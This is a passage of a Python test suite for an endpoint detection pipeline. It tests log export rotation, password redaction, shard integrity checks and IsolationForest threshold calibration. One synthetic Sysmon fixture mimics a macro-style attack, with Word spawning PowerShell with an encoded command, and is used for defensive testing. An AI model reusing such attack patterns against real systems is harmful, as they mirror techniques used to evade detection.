        (crlf_root / rel_path).write_bytes(text_crlf.encode("utf-8"))

        # Source fingerprint normalizes text line endings cleanly while dataset file hash keeps exact bytes
        assert compute_source_fingerprint_sha256(crlf_root) == compute_source_fingerprint_sha256(lf_root)
        assert _sha256_file(crlf_root / rel_path) != _sha256_file(lf_root / rel_path)

        repo_root = Path(__file__).resolve().parents[2]
        prov = collect_source_provenance(repo_root, os_name="windows")
        assert prov["fingerprint_line_ending_normalization"] == "lf_normalized_source_text"
        if (repo_root / ".git").exists():
            assert prov["git_available"] is True
        else:
            assert prov["git_available"] is False
            assert prov["effective_source_revision"].startswith("export-")
        assert len(prov["source_fingerprint_sha256"]) == 64

    def test_real_agent_startup_configs_export_isolation_rotation_and_no_leakage(self, tmp_path):
        repo_root = Path(__file__).resolve().parents[2]
        t0 = 1_700_510_000.0

        # 1. Windows default-disabled startup check in fresh process
        win_def_data = tmp_path / "win_default_data"
        win_def_env = {
            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(win_def_data),
        }
        win_def_env.pop("WINDOWS_NORMALIZED_EXPORT_ENABLED", None)
        win_def_env.pop("WINDOWS_NORMALIZED_EXPORT_DIR", None)
        win_def_script = f"""
import logging, os, sys
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from config.settings import config
from pipeline import WindowsDetectionPipeline
assert config.windows_normalized_export_enabled is False
assert config.normalized_export_dir == os.path.join(config.data_dir, 'research_normalized')
pipe = WindowsDetectionPipeline(logging.getLogger('win_def_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is False
"""
        p_wdef = subprocess.run([sys.executable, "-c", win_def_script], env=win_def_env, capture_output=True, text=True)
        assert p_wdef.returncode == 0, f"Windows default startup check failed: {p_wdef.stderr}"
        assert not (win_def_data / "research_normalized").exists()

        # 2. Windows enabled startup config, rotation, no raw secrets, and failure isolation
        win_en_data = tmp_path / "win_enabled_data"
        win_en_env = {
            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(win_en_data),
            "WINDOWS_NORMALIZED_EXPORT_ENABLED": "true",
            "WINDOWS_NORMALIZED_EXPORT_MAX_BYTES": "4096",
            "WINDOWS_NORMALIZED_EXPORT_MAX_FILES": "2",
            "WINDOWS_NORMALIZED_EXPORT_MAX_TOTAL_BYTES": "12288",
            "ENABLE_SYSTEM_COLLECTION": "false",
            "ENABLE_SYSMON_COLLECTION": "true",
            "WINDOWS_DETECTOR_VERSION": "1.1.0",
            "WINDOWS_ML_MODE": "disabled",
        }
        win_en_script = f"""
import builtins, logging, os, sys
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from pipeline import WindowsDetectionPipeline

pipe = WindowsDetectionPipeline(logging.getLogger('win_en_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is True
assert pipe.normalized_exporter.filename == 'normalized_events.jsonl'
assert os.path.basename(pipe.normalized_exporter.metadata_file) == 'normalized_capture_metadata.json'
pipe.sysmon_collector.is_initialized = False

ckpt_updates = []
for i in range(29):
    pipe._process_channel_batch(type('FakeCol', (), {{
        'log_name': 'Security',
        'current_epoch': 1,
        'collect_once': lambda self, raise_on_error=True, idx=i: [{{
            'timestamp': {_iso(t0)!r},
            'record_id': idx + 1,
            'event_id': 4624,
            'log_name': 'Security',
            'computer': 'PC2-WIN',
            'source_ip': '198.51.100.10',
            'target_user': 'employee1',
            'logon_type': 2,
            'command_line': f'powershell ' + {json.dumps(_synthetic_cli_pair('--password', ' ', 'win_rot'))} + f'_{{idx}} ' + ('Z' * 180),
            'raw_xml': '<Event>do_not_export_raw_xml</Event>',
            'channel_epoch': 1,
        }}],
        'update_checkpoint': lambda self, rid: ckpt_updates.append(rid),
    }})(), 'Security')

# Inject write failure on exporter during alert event; detection + checkpoint MUST still proceed
orig_open = builtins.open
norm_target = pipe.normalized_exporter.output_file
def _fail_norm_open(file, mode='r', *args, **kwargs):
    if str(file) == norm_target and 'a' in str(mode):
        raise OSError('simulated exporter disk full')
    return orig_open(file, mode, *args, **kwargs)

builtins.open = _fail_norm_open
try:
    pipe._process_channel_batch(type('FakeSysmonCol', (), {{
        'log_name': 'Sysmon',
        'current_epoch': 1,
        'collect_once': lambda self, raise_on_error=True: [{{
            'timestamp': {_iso(t0 + 50.0)!r},
            'record_id': 99,
            'event_id': 1,
            'log_name': 'Sysmon',
            'provider': 'Microsoft-Windows-Sysmon',
            'computer': 'PC2-WIN',
            'process_name': 'C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe',
            'parent_process_name': 'winword.exe',
            'command_line': {json.dumps("powershell.exe -EncodedCommand ZQBjAGgAbwA= " + _synthetic_cli_pair("--password", " ", "win_fail_99"))},
            'channel_epoch': 1,
        }}],
        'update_checkpoint': lambda self, rid: ckpt_updates.append(rid),
    }})(), 'Sysmon')
finally:
    builtins.open = orig_open

assert 99 in ckpt_updates
pipe.normalized_exporter.finalize_metadata()
"""
        proc_w = subprocess.run([sys.executable, "-c", win_en_script], env=win_en_env, capture_output=True, text=True)
        assert proc_w.returncode == 0, f"Windows config test failed: {proc_w.stderr}"
        win_effective_root = tmp_path / "win_enabled_data.tgam-mode-test"
        win_norm_dir = win_effective_root / "research_normalized"
        assert (win_norm_dir / "normalized_events.jsonl").is_file()
        assert (win_norm_dir / "normalized_events.jsonl.1").is_file()
        assert not (win_norm_dir / "normalized_events.jsonl.3").exists()
        assert (win_effective_root / "detections" / "detections.jsonl").is_file()
        win_meta = json.loads((win_norm_dir / "normalized_capture_metadata.json").read_text(encoding="utf-8"))
        assert win_meta["routine_non_alert_exported_total"] == 29
        assert win_meta["rotation_count"] >= 1
        assert win_meta["expired_files_removed_count"] >= 1
        assert win_meta["exporter_write_failures"] == 1
        total_disk = sum(p.stat().st_size for p in win_norm_dir.glob("normalized_events.jsonl*"))
        assert total_disk <= 12288
        all_win_text = "".join(p.read_text(encoding="utf-8") for p in win_norm_dir.glob("normalized_events.jsonl*"))
        assert "synthetic_win_rot_placeholder" not in all_win_text
        assert "--password=[REDACTED]" in all_win_text
        assert "do_not_export_raw_xml" not in all_win_text

        # 3. Ubuntu default-disabled & enabled startup config (stdlib-only, ml blocked)
        ubu_def_data = tmp_path / "ubu_default_data"
        ubu_def_env = {**os.environ, "EXECUTION_MODE": "TEST", "DATA_DIR": str(ubu_def_data)}
        ubu_def_env.pop("UBUNTU_NORMALIZED_EXPORT_ENABLED", None)
        ubu_def_script = f"""
import logging, os, sys
sys.modules['ml'] = None
sys.modules['ml.native_ml'] = None
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from config.settings import config
from pipeline import UbuntuDetectionPipeline
assert config.ubuntu_normalized_export_enabled is False
pipe = UbuntuDetectionPipeline(logging.getLogger('ubu_def_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is False
"""
        p_udef = subprocess.run([sys.executable, "-c", ubu_def_script], env=ubu_def_env, capture_output=True, text=True)
        assert p_udef.returncode == 0, f"Ubuntu default startup check failed: {p_udef.stderr}"
        assert not (ubu_def_data / "research_normalized").exists()

        ubu_en_data = tmp_path / "ubu_enabled_data"
        ubu_en_env = {
            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(ubu_en_data),
            "UBUNTU_NORMALIZED_EXPORT_ENABLED": "true",
            "ENABLE_PROCESS_COLLECTION": "false",
        }
        ubu_en_script = f"""
import logging, os, sys
sys.modules['ml'] = None
sys.modules['ml.native_ml'] = None
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from pipeline import UbuntuDetectionPipeline

pipe = UbuntuDetectionPipeline(logging.getLogger('ubu_en_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is True
assert pipe.normalized_exporter.filename == 'normalized_events.jsonl'
fake_col = type('FakeUbuCol', (), {{
    'channel': 'auth.log',
    'current_epoch': 1,
    'update_checkpoint': lambda self, rid, off: None,
}})()
pipe._process_channel_records([
    {{
        'hostname': 'pc3-ubuntu',
        'timestamp': {_iso(t0)!r},
        'record_id': 1,
        'byte_offset': 64,
        'event_subtype': 'ssh_login_success',
        'auth_status': 'accepted',
        'source_ip': '198.51.100.20',
        'username': 'ubuntu',
        'process': 'sshd',
    }}
], fake_col, pipe.normalizer.normalize)
proc_col = type('FakeProcCol', (), {{
    'channel': 'proc_snapshot',
    'current_epoch': 1,
    'update_checkpoint': lambda self, rid, off: None,
}})()
pipe._process_channel_records([
    {{
        'hostname': 'pc3-ubuntu',
        'timestamp': {_iso(t0 + 5.0)!r},
        'record_id': 2,
        'byte_offset': 128,
        'name': 'ssh',
        'cmdline': {json.dumps("ssh " + _synthetic_cli_pair("--password", " ", "ubu_cfg_01"))},
        'username': 'ubuntu',
    }}
], proc_col, pipe.normalizer.normalize_process_event)
pipe.normalized_exporter.finalize_metadata()
"""
        proc_u = subprocess.run([sys.executable, "-c", ubu_en_script], env=ubu_en_env, capture_output=True, text=True)
        assert proc_u.returncode == 0, f"Ubuntu config test failed: {proc_u.stderr}"
        ubu_norm_dir = tmp_path / "ubu_enabled_data.tgam-mode-test" / "research_normalized"
        assert (ubu_norm_dir / "normalized_events.jsonl").is_file()
        assert (ubu_norm_dir / "normalized_capture_metadata.json").is_file()
        ubu_raw = (ubu_norm_dir / "normalized_events.jsonl").read_text(encoding="utf-8")
        assert "synthetic_ubu_cfg_01_placeholder" not in ubu_raw
        assert "--password=[REDACTED]" in ubu_raw
        ubu_meta = json.loads((ubu_norm_dir / "normalized_capture_metadata.json").read_text(encoding="utf-8"))
        assert ubu_meta["routine_non_alert_exported_total"] == 2
        assert any(g["channel"] == "proc_process" and g["gap_kind"] == "collector_disabled" for g in ubu_meta["collector_visibility_gaps"])

        # PC1 imports PC3 Ubuntu export read-only cleanly
        pc3_man = run_physical_capture_workflow(
            os_name="ubuntu",
            events_jsonl_path=ubu_norm_dir / "normalized_events.jsonl",
        )
        assert pc3_man["capture_completeness"]["interval_completeness_status"] == "COMPLETE"
        assert pc3_man["input_provenance"]["source_dataset_kind"] == "complete_normalized_export"


class TestW1AProvenanceAndCalibrationHardening:
    @staticmethod
    def _write_shard_series(
        base_dir: Path,
        shard_specs: List[Tuple[str, List[Dict[str, Any]]]],
        *,
        include_sidecar: bool = True,
    ) -> Path:
        base_dir.mkdir(parents=True, exist_ok=True)
        retained: List[Dict[str, Any]] = []
        total_obs = 0
        total_bytes = 0
        first_ts: str | None = None
        last_ts: str | None = None
        channels = set()

        for fname, evs in shard_specs:
            fp = base_dir / fname
            content = "".join(json.dumps(e, sort_keys=True) + "\n" for e in evs)
            fp.write_bytes(content.encode("utf-8"))
            sha = hashlib.sha256(fp.read_bytes()).hexdigest()
            sz = fp.stat().st_size
            retained.append(
                {
                    "filename": fname,
                    "byte_size": sz,
                    "line_count": len(evs),
                    "sha256": sha,
                }
            )
            total_obs += len(evs)
            total_bytes += sz
            for ev in evs:
                ts = str(ev["timestamp"])
                if first_ts is None or ts < first_ts:
                    first_ts = ts
                if last_ts is None or ts > last_ts:
                    last_ts = ts
                ch = (ev.get("evidence") or {}).get("log_name")
                if ch:
                    channels.add(ch)

        if include_sidecar:
            sidecar = {
                "schema_version": "normalized_capture_metadata_v1",
                "os": "windows",
                "active_file": "normalized_events.jsonl",
                "retained_files": retained,
                "rotation_count": max(0, len(shard_specs) - 1),
                "expired_files_removed_count": 0,
                "expired_bytes_removed_total": 0,
                "exporter_write_attempts": total_obs,
                "exporter_write_failures": 0,
                "last_exporter_error": None,
                "exported_bytes_total": total_bytes,
                "exported_observations_total": total_obs,
                "routine_non_alert_exported_total": total_obs,
                "alert_tagged_exported_total": 0,
                "collector_visibility_gaps": [],
                "observed_channels": sorted(channels),
                "first_observed_utc": first_ts,
                "last_observed_utc": last_ts,
            }
            (base_dir / "normalized_capture_metadata.json").write_text(
                json.dumps(sidecar, indent=2, sort_keys=True),
                encoding="utf-8",
            )
        return base_dir / "normalized_events.jsonl"

    @staticmethod
    def _build_session_specs(events: List[Dict[str, Any]]) -> Tuple[List[Dict[str, Any]], List[NativeScenarioLabel]]:
        sess_json: List[Dict[str, Any]] = []
        scenarios: List[NativeScenarioLabel] = []
        block_ranges = [
            ("sc_b0", min(e["timestamp"] for e in events if e["event_id"].startswith("b0_")), max(e["timestamp"] for e in events if e["event_id"].startswith("b0_"))),
            ("sc_b1", min(e["timestamp"] for e in events if e["event_id"].startswith("b1_")), max(e["timestamp"] for e in events if e["event_id"].startswith("b1_"))),
            ("sc_b2", min(e["timestamp"] for e in events if e["event_id"].startswith("b2_")), max(e["timestamp"] for e in events if e["event_id"].startswith("b2_"))),
        ]
        for sc_id, s_ts, e_ts in block_ranges:
            sess_json.append(
                {
                    "session_id": sc_id,
                    "os_name": "windows",
                    "host_identity": "WIN-HOST-1",
                    "agent_id": "agt-win-1",
                    "activity_class": "verified_benign",
                    "start_timestamp_utc": s_ts,
                    "end_timestamp_utc": e_ts,
                    "expected_channels": ["Security"],
                    "ground_truth_provenance": f"operator_verified_{sc_id}",
                    "independent_evidence_ref": f"lab://{sc_id}",
                }
            )
            t_s = datetime.fromisoformat(s_ts.replace("Z", "+00:00")).timestamp()
            t_e = datetime.fromisoformat(e_ts.replace("Z", "+00:00")).timestamp()
            scenarios.append(
                NativeScenarioLabel(
                    scenario_id=sc_id,
                    os_name="windows",
                    start_epoch=t_s,
                    end_epoch=t_e,
                    label_category=LabelCategory.VERIFIED_BENIGN,
                    label_source=f"operator_verified_{sc_id}",
                    telemetry_origin="genuine_windows",
                    hostname="WIN-HOST-1",
                    agent_id="agt-win-1",
                    independent_evidence_ref=f"lab://{sc_id}",
                )
            )
        return sess_json, scenarios

    def test_w1a_multishard_fingerprint_ordering_single_compat_and_mutations(self, tmp_path):
        from ml.native_ml.export_adapter import load_endpoint_exports_readonly

        t0 = 1_700_900_000.0
        shards = [
            ("normalized_events.jsonl.10", [_win_event(f"e10-{i}", t0 + i, 4624) for i in range(2)]),
            ("normalized_events.jsonl.2", [_win_event(f"e2-{i}", t0 + 10 + i, 4624) for i in range(2)]),
            ("normalized_events.jsonl.1", [_win_event(f"e1-{i}", t0 + 20 + i, 4624) for i in range(2)]),
            ("normalized_events.jsonl", [_win_event(f"ea-{i}", t0 + 30 + i, 4624) for i in range(2)]),
        ]
        # Build all 1..10 sequence cleanly for shard ordering test (.10 .. .1 + active)
        full_shards = [("normalized_events.jsonl.10", shards[0][1])]
        for idx in range(9, 0, -1):
            if idx == 2:
                full_shards.append(("normalized_events.jsonl.2", shards[1][1]))
            elif idx == 1:
                full_shards.append(("normalized_events.jsonl.1", shards[2][1]))
            else:
                full_shards.append((f"normalized_events.jsonl.{idx}", [_win_event(f"e{idx}-0", t0 + 5.0 + (10 - idx) * 0.1, 4624)]))
        full_shards.append(("normalized_events.jsonl", shards[3][1]))

        d_multi = tmp_path / "multi_series"
        primary = self._write_shard_series(d_multi, full_shards)
        events, meta = load_endpoint_exports_readonly(primary, expected_os="windows", source_format="jsonl")

        ordered_names = [entry["filename"] for entry in meta["verified_file_hashes"]]
        assert ordered_names[0] == "normalized_events.jsonl.10"
        assert ordered_names[-3:] == ["normalized_events.jsonl.2", "normalized_events.jsonl.1", "normalized_events.jsonl"]

        # Exact streaming SHA-256 over ordered shards must match export_sha256 and differ from active shard alone
        stream_h = hashlib.sha256()
        for fname in ordered_names:
            stream_h.update((d_multi / fname).read_bytes())
        expected_series_sha = stream_h.hexdigest()
        active_sha = hashlib.sha256(primary.read_bytes()).hexdigest()

        assert meta["export_sha256"] == expected_series_sha
        assert meta["active_file_sha256"] == active_sha
        assert meta["export_sha256"] != active_sha
        assert meta["export_sha256_scope"] == "ordered_shard_series"
        assert meta["fingerprint_algorithm"] == "sha256_ordered_shard_stream_v1"
        assert len(events) == sum(len(evs) for _, evs in full_shards)

        # Mutating each shard (oldest .10, intermediate .2, .1, and active) changes export_sha256
        seen_hashes = {expected_series_sha}
        for target_name in ("normalized_events.jsonl.10", "normalized_events.jsonl.2", "normalized_events.jsonl.1", "normalized_events.jsonl"):
            mut_dir = tmp_path / f"mut_{target_name.replace('.', '_')}"
            mut_specs = [(fn, list(evs)) for fn, evs in full_shards]
            for j, (fn, evs) in enumerate(mut_specs):
                if fn == target_name:
                    mut_specs[j] = (fn, evs + [_win_event(f"extra_{fn}", t0 + 99.0, 4624)])
                    break
            mut_primary = self._write_shard_series(mut_dir, mut_specs)
            _, mut_meta = load_endpoint_exports_readonly(mut_primary, expected_os="windows", source_format="jsonl")
            assert mut_meta["export_sha256"] not in seen_hashes
            seen_hashes.add(mut_meta["export_sha256"])

        # Single-file JSONL export preserves backward-compatible single-file SHA-256
        d_single = tmp_path / "single_series"
        single_primary = self._write_shard_series(d_single, [("normalized_events.jsonl", shards[3][1])])
        _, single_meta = load_endpoint_exports_readonly(single_primary, expected_os="windows", source_format="jsonl")
        single_raw_sha = hashlib.sha256(single_primary.read_bytes()).hexdigest()
        assert single_meta["export_sha256"] == single_raw_sha
        assert single_meta["active_file_sha256"] == single_raw_sha
        assert single_meta["export_sha256_scope"] == "single_file"

    def test_w1a_multishard_failure_modes_and_manifest_propagation(self, tmp_path):
        from ml.native_ml.export_adapter import load_endpoint_exports_readonly

        t0 = 1_700_910_000.0
        # 3 clean chronological blocks (train=80, val=80, test=50 -> 210 total >= default min_baseline_rows=200) across 3 rotated shards
        b0 = [_win_event(f"b0_{i}", t0 + i * 2.0, 4624, ip=f"198.51.100.{10 + (i % 5)}") for i in range(79)]
        b0.append(
            _win_event(
                "b0_proc",
                t0 + 160.0,
                1,
                ip=None,
                channel="Sysmon",
                proc="C:\\Windows\\System32\\svchost.exe",
                cmd="svchost.exe -k netsvcs",
            )
        )
        b1 = [_win_event(f"b1_{i}", t0 + 1200.0 + i * 2.0, 4624, ip=f"198.51.100.{20 + (i % 7)}") for i in range(80)]
        b2 = [_win_event(f"b2_{i}", t0 + 2400.0 + i * 2.0, 4624, ip=f"198.51.100.{30 + (i % 5)}") for i in range(50)]
        shard_specs = [
            ("normalized_events.jsonl.2", b0),
            ("normalized_events.jsonl.1", b1),
            ("normalized_events.jsonl", b2),
        ]
        all_events = b0 + b1 + b2
        sess_json, scenarios = self._build_session_specs(all_events)
        sess_path = tmp_path / "sessions.json"
        sess_path.write_text(json.dumps({"sessions": sess_json}), encoding="utf-8")

        d_clean = tmp_path / "clean_3shard"
        primary = self._write_shard_series(d_clean, shard_specs)
        man = run_physical_capture_workflow(
            os_name="windows",
            events_jsonl_path=primary,
            sessions_json_path=sess_path,
            output_manifest_path=tmp_path / "clean_acceptance.json",
        )
        assert man["capture_completeness"]["interval_completeness_status"] == "COMPLETE"
        assert man["qualification_baseline"]["status"] == "QUALIFIED"
        full_sha = man["input_provenance"]["export_sha256"]
        assert man["qualification_baseline"]["data_sha256"] == full_sha
        assert man["input_provenance"]["export_sha256_scope"] == "ordered_shard_series"
        assert full_sha != man["input_provenance"]["active_file_sha256"]

        # Propagate multi-shard fingerprint into IsolationForest manifest
        loaded_events, meta = load_endpoint_exports_readonly(primary, expected_os="windows", source_format="jsonl")
        records = build_native_dataset("windows", loaded_events, scenarios=scenarios)
        pol = QualificationPolicy(min_baseline_rows=10, min_time_span_seconds=900.0, embargo_seconds=900.0)
        if_res = train_native_isolation_forest(
            records,
            tmp_path / "if_prop",
            IsolationForestConfig(os_name="windows", n_estimators=20),
            qualification_policy=pol,
            dataset_sha256=meta["export_sha256"],
            dataset_sha256_scope=meta["export_sha256_scope"],
            dataset_fingerprint_algorithm=meta["fingerprint_algorithm"],
        )
        assert if_res.manifest["dataset_sha256"] == full_sha
        assert if_res.manifest["qualification_report"]["data_sha256"] == full_sha
        assert if_res.manifest["dataset_sha256_scope"] == "ordered_shard_series"
        assert if_res.manifest["dataset_fingerprint_algorithm"] == "sha256_ordered_shard_stream_v1"

        # Missing shard (.1 deleted) -> NOT_QUALIFIED fail-closed
        d_miss = tmp_path / "missing_shard"
        p_miss = self._write_shard_series(d_miss, shard_specs)
        (d_miss / "normalized_events.jsonl.1").unlink()
        m_miss = run_physical_capture_workflow(os_name="windows", events_jsonl_path=p_miss, sessions_json_path=sess_path)
        assert m_miss["capture_completeness"]["interval_completeness_status"] == "PARTIAL"
        assert m_miss["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # Unexpected extra shard (.3 not listed in sidecar) -> NOT_QUALIFIED fail-closed
        d_unexp = tmp_path / "unexpected_shard"
        p_unexp = self._write_shard_series(d_unexp, shard_specs)
        (d_unexp / "normalized_events.jsonl.3").write_text(json.dumps(b0[0]) + "\n", encoding="utf-8")
        m_unexp = run_physical_capture_workflow(os_name="windows", events_jsonl_path=p_unexp, sessions_json_path=sess_path)
        assert m_unexp["capture_completeness"]["interval_completeness_status"] == "PARTIAL"
        assert any(
            str(r).startswith("unexpected_retained_file:normalized_events.jsonl.3")
            for r in m_unexp["input_provenance"]["transfer_incompleteness_reasons"]
        )
        assert m_unexp["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # Corrupted byte without updating sidecar -> sha256_mismatch -> NOT_QUALIFIED
        d_corrupt_hash = tmp_path / "corrupt_hash"
        p_ch = self._write_shard_series(d_corrupt_hash, shard_specs)
        (d_corrupt_hash / "normalized_events.jsonl.2").write_text(
            (d_corrupt_hash / "normalized_events.jsonl.2").read_text(encoding="utf-8") + json.dumps(b0[0]) + "\n",
            encoding="utf-8",
        )
        m_ch = run_physical_capture_workflow(os_name="windows", events_jsonl_path=p_ch, sessions_json_path=sess_path)
        assert m_ch["qualification_baseline"]["status"] == "NOT_QUALIFIED"
        assert any(
            str(r).startswith("sha256_mismatch:normalized_events.jsonl.2")
            for r in m_ch["input_provenance"]["transfer_incompleteness_reasons"]
        )

        # Malformed JSON inside a rotated shard fails closed on parse
        d_bad_json = tmp_path / "bad_json_shard"
        p_bj = self._write_shard_series(d_bad_json, shard_specs)
        (d_bad_json / "normalized_events.jsonl.1").write_text("{corrupt-json\n", encoding="utf-8")
        with pytest.raises(json.JSONDecodeError):
            load_endpoint_exports_readonly(p_bj, expected_os="windows", source_format="jsonl")

    def test_w1a_exact_threshold_precision_and_eval_serving_parity(self, tmp_path):
        from unittest.mock import patch
        import numpy as np
        from sklearn.ensemble import IsolationForest
        from ml.native_ml.models_iforest import _calibrate_validation_threshold, _score_distribution

        # Replicate Session B2 rounding geometry deterministically: quantile = 0.091631991892 (rounds up at 6dp to 0.091632)
        val_arr = np.linspace(0.0, 0.08, 98, dtype=np.float64)
        exact_boundary = 0.091631991892
        val_arr = np.concatenate([val_arr, np.array([exact_boundary, 0.12], dtype=np.float64)])
        # Build deterministic IsolationForest training stream with exact val=100 rows (2 warm + 98 ben_val_*)
        events, scenarios = _generate_supervised_multi_host_stream("windows")
        t_val_base = 1_700_502_660.0
        events = [e for e in events if not e["event_id"].startswith("ben_val_")]
        for i in range(98):
            events.append(_win_event(f"ben_val_{i}", t_val_base + i * 2.0, 4624, host="WINDOWS-H1", agent="agt-windows-1", ip="198.51.100.10"))
        # Adjust sc_val_benign end_epoch to include all 97 events cleanly inside block before sc_val_attack
        scenarios = [
            NativeScenarioLabel(
                scenario_id=s.scenario_id,
                os_name=s.os_name,
                start_epoch=s.start_epoch,
                end_epoch=(t_val_base + 210.0) if s.scenario_id == "sc_val_benign" else s.end_epoch,
                label_category=s.label_category,
                label_source=s.label_source,
                telemetry_origin=s.telemetry_origin,
            )
            for s in scenarios
            if s.scenario_id != "sc_val_attack"
        ]
        # Adjust test block start so attack-free val has >= 900s embargo before test
        records = build_native_dataset("windows", events, scenarios)
        pol = QualificationPolicy(min_baseline_rows=10, min_time_span_seconds=900.0, embargo_seconds=900.0)

        probe_queue: List[float] = []

        def _fake_decision_function(self_if, X):
            n = len(X)
            if n == 100:
                return -val_arr
            if n == 1 and probe_queue:
                return -np.asarray([probe_queue.pop(0)], dtype=np.float64)
            return -np.zeros((n,), dtype=np.float64)

        with patch.object(IsolationForest, "decision_function", _fake_decision_function):
            res = train_native_isolation_forest(
                records,
                tmp_path / "exact_thr_iforest",
                IsolationForestConfig(os_name="windows", n_estimators=10),
                qualification_policy=pol,
            )

        assert res.status == "QUALIFIED"
        thr = res.manifest["threshold_policy"]["threshold_value"]
        expected_q = float(np.quantile(val_arr, 0.98))
        assert thr == expected_q
        assert thr != round(thr, 6)
        assert res.manifest["evaluation_report"]["threshold_value"] == expected_q
        assert res.manifest["threshold_policy"]["threshold_comparison"] == ">="

        # Verify offline _score_distribution and runtime VerifiedLoadedModel parity across (below, equal, above)
        reg = NativeModelRegistry(tmp_path / "reg_parity")
        reg.register_model(res.manifest_path)
        loaded = reg.load_verified_model(res.manifest_path, expected_os="windows", min_execution_mode="shadow")
        assert loaded.threshold_value == thr
        assert loaded.threshold_comparison == ">="

        # Force exact float64 probe scores via probe_queue to verify (below, equal, above) decision parity at 1e-8 precision
        probe_scores = np.array([thr - 1e-8, thr, thr + 1e-8], dtype=np.float64)
        offline_dist = _score_distribution(probe_scores, thr, 1.0, comparison=">=")
        assert offline_dist["alert_count"] == 2  # equal and above

        sample_feat = dict(records[0].ordered_features)

        probe_queue.extend(probe_scores.tolist())
        with patch.object(IsolationForest, "decision_function", _fake_decision_function):
            preds_ge = []
            for _ in probe_scores:
                _, pred, _, _ = loaded.score_feature_dict(sample_feat)
                preds_ge.append(pred)
        assert preds_ge == [False, True, True]

        # Strict '>' calibration path when a tie cliff sits at q98 with a populated tail strictly above threshold
        strict_val = np.concatenate([np.linspace(0.0, 0.4, 90), np.full(9, 0.5), np.array([0.85])], dtype=np.float64)
        s_thr, s_diag = _calibrate_validation_threshold(strict_val, quantile=0.98, excess_tolerance=0.01)
        assert s_thr == 0.5
        assert s_diag["threshold_comparison"] == ">"
        assert s_diag["threshold_calibration_status"] == "CALIBRATED_STRICT_GT"
        assert s_diag["calibration_qualified"] is True
        assert s_diag["val_strictly_above_count"] == 1
        assert s_diag["val_observed_alert_rate"] == pytest.approx(0.01)

        loaded.threshold_comparison = ">"
        loaded.threshold_value = s_thr
        probe_strict = np.array([s_thr - 1e-8, s_thr, s_thr + 1e-8], dtype=np.float64)
        assert int(np.sum(probe_strict > s_thr)) == 1
        probe_queue.extend(probe_strict.tolist())
        with patch.object(IsolationForest, "decision_function", _fake_decision_function):
            preds_gt = []
            for _ in probe_strict:
                _, pred, _, _ = loaded.score_feature_dict(sample_feat)
                preds_gt.append(pred)
        assert preds_gt == [False, False, True]

    def test_w1a_saturation_ceiling_fails_closed_and_calibration_invariant_to_test(self, tmp_path):
        from unittest.mock import patch
        import numpy as np
        from sklearn.ensemble import IsolationForest

        # Deterministic stream with exact val=100 rows (2 warm + 98 ben_val_*) and modifiable test block
        events, scenarios = _generate_supervised_multi_host_stream("windows")
        t_val_base = 1_700_502_660.0
        events = [e for e in events if not e["event_id"].startswith("ben_val_")]
        for i in range(98):
            events.append(_win_event(f"ben_val_{i}", t_val_base + i * 2.0, 4624, host="WINDOWS-H1", agent="agt-windows-1", ip="198.51.100.10"))
        scenarios = [
            NativeScenarioLabel(
                scenario_id=s.scenario_id,
                os_name=s.os_name,
                start_epoch=s.start_epoch,
                end_epoch=(t_val_base + 210.0) if s.scenario_id == "sc_val_benign" else s.end_epoch,
                label_category=s.label_category,
                label_source=s.label_source,
                telemetry_origin=s.telemetry_origin,
            )
            for s in scenarios
            if s.scenario_id != "sc_val_attack"
        ]
        records = build_native_dataset("windows", events, scenarios)
        pol = QualificationPolicy(min_baseline_rows=10, min_time_span_seconds=900.0, embargo_seconds=900.0)

        # Ceiling tie saturation: 90 scores below, 10 tied at max=0.5 (gt_count == 0 -> must NOT approve '>')
        saturated_val = np.concatenate([np.linspace(0.0, 0.3, 90), np.full(10, 0.5)], dtype=np.float64)

        def _make_dec_fn(test_scores_override: np.ndarray):
            def _dec(self_if, X):
                n = len(X)
                if n == 100:
                    return -saturated_val
                if n == len(test_scores_override):
                    return -test_scores_override
                return -np.zeros((n,), dtype=np.float64)
            return _dec

        test_ben_count = sum(1 for r in records if r.scenario_id == "sc_test_benign" and r.can_predict)
        t_scores_a = np.zeros((test_ben_count,), dtype=np.float64)
        t_scores_b = np.full((test_ben_count,), 999.0, dtype=np.float64)

        with patch.object(IsolationForest, "decision_function", _make_dec_fn(t_scores_a)):
            res_a = train_native_isolation_forest(
                records,
                tmp_path / "sat_a",
                IsolationForestConfig(os_name="windows", n_estimators=10),
                qualification_policy=pol,
            )
        with patch.object(IsolationForest, "decision_function", _make_dec_fn(t_scores_b)):
            res_b = train_native_isolation_forest(
                records,
                tmp_path / "sat_b",
                IsolationForestConfig(os_name="windows", n_estimators=10),
                qualification_policy=pol,
            )

        assert res_a.status == "NOT_QUALIFIED"
        man = res_a.manifest
        assert man["threshold_calibration_status"] == "TIE_SATURATED_REVIEW_REQUIRED"
        assert man["validation_status"] == "NOT_QUALIFIED"
        assert man["lifecycle_state"] == "EXPERIMENTAL"
        assert man["permitted_execution_mode"] == "disabled"
        assert man["threshold_policy"]["threshold_comparison"] == ">="

        diag = man["evaluation_report"]["calibration_diagnostics"]
        assert diag["val_sample_count"] == 100
        assert diag["val_unique_score_count"] == 91
        assert diag["val_tie_count_at_threshold"] == 10
        assert diag["val_tie_rate_at_threshold"] == pytest.approx(0.1)
        assert diag["val_strictly_above_count"] == 0
        assert diag["target_benign_alert_rate"] == pytest.approx(0.02)
        assert diag["max_acceptable_val_alert_rate"] == pytest.approx(0.03)
        assert diag["val_observed_alert_rate"] == pytest.approx(0.1)

        # Invariance check: drastically altering held-out test scores never alters val threshold/calibration
        assert res_b.manifest["threshold_policy"] == man["threshold_policy"]
        assert res_b.manifest["evaluation_report"]["calibration_diagnostics"] == diag
